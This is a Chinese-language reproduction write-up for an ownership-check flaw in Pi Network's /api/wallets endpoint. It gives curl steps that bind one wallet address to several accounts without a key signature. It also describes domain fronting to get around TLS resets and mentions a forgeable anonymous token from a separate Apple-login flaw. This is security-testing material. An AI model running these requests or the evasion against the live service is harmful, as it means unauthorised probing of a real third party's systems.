# Pi/SocialChain /api/wallets：无所有权证明绑定 + 仅账号内唯一

## 0. 原理 / 适用面

`POST /api/wallets` 只做两件事：校验 `Authorization: Bearer` 和 `public_key` 是否是格式合法的 G 地址（Stellar/Pi strkey）。它：

- 不发起 challenge，不要求对 `public_key` 做签名（无私钥持有证明）；
- 唯一性约束只在**账号内**生效（同账号重复绑定返回 `already_created`）；
- 不校验该地址是否已被其他账号绑定。

结果：任意账号可把任意合法外部地址标记为 `created:true`；同一地址可同时锚定到任意多个身份，`/api/wallets/status` 双方都显示 `created:true` 且 `confirmed_address:null`，归属存在歧义。本例未发现可据此取财/接管他人资产的路径，severity low。

## 1. 前置条件

- 任意可自建账号的有效 Doorkeeper Bearer（同目标存在 Apple 登录验签缺失，可匿名自签拿 full_access，无需真实身份）。
- 一个格式合法的 G 地址：可离线用 strkey 生成，**不需要持有私钥**。
- 传输：本机出口对 `SNI=api.minepi.com` 可能被重置，用域前置：
  ```bash
  curl --noproxy '*' --resolve example.com:443:<LB_IP> https://example.com/<path> \
       -H 'Host: api.minepi.com'
  ```
- 请求头带 `w: 2`（前端 axios 固定头，建议保持一致）；`Content-Type: application/json`。

## 2. 复现（A/B 双账号）

```bash
T=https://api.minepi.com
KEY='<合法 G 地址，可离线生成>'
# 通过域前置时把 $T/api/... 换成 https://example.com/api/... 并加 --resolve + Host

# ① 账号 A 绑定（无签名/挑战）
curl -sS --noproxy '*' -X POST "$T/api/wallets" \
  -H "Authorization: Bearer <TOKEN_A>" -H 'w: 2' \
  -H 'Content-Type: application/json' \
  --data "{\"public_key\":\"$KEY\"}"
# → 201 {"created":true}

# ② A 重放同一 key（账号内唯一）
# → 400 {"created":false,"error":"already_created"}

# ③ 账号 B 绑定同一 key（全局唯一缺失）
curl ... -H "Authorization: Bearer <TOKEN_B>" 同上 body
# → 201 {"created":true}

# ④ 双方状态
curl -sS --noproxy '*' "$T/api/wallets/status" \
  -H "Authorization: Bearer <TOKEN_A或B>" -H 'w: 2'
# → 200 {"created":true,"confirmed_address":null}（两者一致）
```

## 3. 判据

1. A 首次绑定 → `201 {"created":true}`（无任何签名/挑战字段）。
2. A 重放 → `400 already_created`（账号内唯一成立）。
3. B 绑定同一 key → `201 {"created":true}`（全局/归属校验缺失，核心判据）。
4. A、B 的 status 都为 `created:true`，`confirmed_address` 均为 null。
5. 阴性对照：无/垃圾 Bearer → 401；`public_key=not_a_key` → 400 `invalid_public_key`。

## 4. 失败时的常见原因

| 现象 | 原因 | 处理 |
|---|---|---|
| 401 空体 | Bearer 无效/过期 | 重新自建账号取 token |
| 400 invalid_public_key | strkey 校验和/前缀不对 | 用 strkey 库离线生成 G 地址 |
| TLS 被重置 | 出口对 SNI=api.minepi.com 重置 | 域前置：`--resolve example.com:443:<LB_IP>` + `Host: api.minepi.com` |
| 第一步就返回 400/401 带 challenge | 目标已加签名挑战 | 路线已修复，收手 |
| 只能自己账号查到 created:true | 目标加了全局唯一 | 对比两个账号再确认 |

## 5. 影响边界

- 只证明「绑定写入 + 归属校验」缺失，未发现提现/转账/资产接管路径。
- 配合匿名自建账号可批量把同一外部地址锚定到任意身份，属身份/资源归属层问题，定 low。
- 前端 onramp 错误串存在 `wallet_already_exists / This wallet has already been activated`，说明其它激活路径依赖全局唯一，与该接口行为不一致，是后续验证归属歧义的切入点。
